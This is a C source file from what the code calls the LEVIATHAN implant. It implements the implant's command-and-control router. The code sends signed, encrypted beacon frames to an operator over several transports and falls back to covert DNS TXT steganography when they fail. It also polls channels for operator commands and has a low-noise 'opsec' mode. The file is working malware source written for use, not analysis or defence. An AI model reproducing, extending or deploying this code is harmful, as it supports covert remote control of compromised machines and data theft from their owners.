/*
 * LEVIATHAN — C2 ROUTER (router.c)
 *
 * Replaces the old net_main.c::lv_c2_send / lv_c2_recv /
 * lv_connect_protocol. Walks the registry via net_transport_at(),
 * picks best transport via net_transport_pick(), ships frames via the
 * pooled channel (pool.c), and falls back to the stego module when no
 * transport survives.
 *
 * All wire payloads go through the NetMsg envelope declared in
 * include/network.h. The envelope carries a SHA3-512 signature over
 * header+payload so the operator side can authenticate the implant
 * even on an unauthenticated transport like raw deaddrop.
 */

#include "../include/leviathan.h"
#include "../include/network.h"
#include "transport.h"

#include <stdlib.h>
#include <string.h>

/* handshake.c owns the envelope builder/verifier */
extern u32 lv_netmsg_build(NetMsg *out, u16 type,
                           const u8 *payload, u32 plen, u16 flags);
extern int lv_netmsg_verify(const NetMsg *m);

/* ═══════ SEND ═══════ */
int lv_c2_send(u8 *data, u32 len)
{
    NetMsg msg;
    NetChannel *ch = NULL;
    u8  netmsg_buf[NET_MAX_MSG];
    u32 msg_len, i;
    int sent_via_transport = 0;

    if (!data || len > sizeof(msg.payload)) return 0;
    if (!g_state.crypto.session_active) lv_crypto_session_start();

    msg_len = lv_netmsg_build(&msg, NMT_BEACON, data, len,
                              NET_FLAG_RELIABLE);
    if (!msg_len) return 0;
    if (msg_len > sizeof(netmsg_buf)) msg_len = sizeof(netmsg_buf);
    memcpy(netmsg_buf, &msg, msg_len);

    /* Try the highest-reliability live transport first; fall back
     * progressively to every other transport in registry order. */
    for (i = 0; i < (u32)net_transport_count(); i++) {
        const struct Transport *t = net_transport_at(i);
        u8  reply[NET_MAX_MSG];
        int r;

        if (!t) continue;
        if (!net_pool_acquire(t->proto, &ch)) continue;

        if (t->exchange) {
            NetEndpoint ep;
            memset(&ep, 0, sizeof(ep));
            ep.port       = LV_C2_PORT;
            ep.timeout_ms = 5000;
            memcpy(reply, netmsg_buf, msg_len);
            r = t->exchange(&ep, (NetMsg *)reply, reply, sizeof(reply));
            r = (r > 0) ? r : 0;   /* normalise to 0/some */
        } else {
            r = net_send_framed(ch->sock, netmsg_buf, msg_len);
        }
        net_pool_release(ch);

        if (r > 0) {
            sent_via_transport = 1;
            ch->msgs_out++;
            if (g_state.opsec_level > 0.8f) break;   /* low-noise mode */
        }
    }

    /* Last-resort stego fallback over DNS TXT. */
    if (!sent_via_transport)
        lv_stego_dns_txt(netmsg_buf, msg_len);

    /* Persist the message in case no transport survived at all. The
     * operator-side controller can NACK via NMT_ACK and trigger retry. */
    (void)net_oq_push(&msg);
    return 1;
}

/* ═══════ RECEIVE ═══════ */
int lv_c2_recv(u8 **data, u32 *len)
{
    u8  *plain = NULL;
    u32  i;
    int  rc;

    if (data) *data = NULL;
    if (len)  *len  = 0;
    if (!data || !len) return 0;

    /* Round-robin poll every channel in the pool with a short timeout.
     * First authenticated, decrypted frame wins. */
    for (i = 0; i < g_net_pool_count; i++) {
        NetChannel *ch = &g_net_pool[i];
        const struct Transport *t;
        NetMsg msg;
        u8     buf[NET_MAX_MSG];
        u32    got = 0;

        if (ch->sock == INVALID_SOCKET) continue;
        t = net_transport_get((Protocol)ch->proto);
        if (!t) continue;

        if (t->recv) {
            rc = t->recv(ch->sock, buf, sizeof(buf));
            if (rc <= 0) continue;
            got = (u32)rc;
        } else {
            rc = net_recv_framed(ch->sock, buf, sizeof(buf), &got);
            if (rc <= 0) continue;
        }
        ch->msgs_in++;

        /* Verify envelope + signature. */
        if (got < sizeof(NetMsg) - sizeof(msg.payload)) continue;
        memcpy(&msg, buf, got);
        if (msg.magic != NET_MSG_MAGIC) continue;
        if (!lv_netmsg_verify(&msg)) continue;

        /* Decrypt the inner payload (Kyber-AES-GCM via crypto module). */
        plain = (u8 *)malloc(LV_MAX_PAYLOAD);
        if (!plain) continue;
        {
            u32 plain_len = 0;
            if (!lv_crypto_decrypt(msg.payload, msg.payload_len,
                                   plain, &plain_len)) {
                free(plain); plain = NULL;
                continue;
            }
            *data = plain;
            *len  = plain_len;
            ch->last_recv = GetTickCount64();
            /* Mark ACK in outbound queue so the beacon frame can drop. */
            net_oq_drop(msg.seq);
            return 1;
        }
    }
    return 0;
}

/* ═══════ COMPAT SHIM ═══════
 * Old code called lv_connect_protocol(proto, cipher, clen). Now goes
 * through net_pool_acquire; the symbol stays so legacy call sites
 * keep linking. */
int lv_connect_protocol(Protocol proto, u8 *data, u32 len)
{
    NetChannel *ch = NULL;
    int rc;
    if (!data || len > LV_MAX_PAYLOAD) return 0;
    if (!net_pool_acquire(proto, &ch)) return 0;
    rc = net_send_framed(ch->sock, data, len);
    net_pool_release(ch);
    return rc > 0 ? 1 : 0;
}
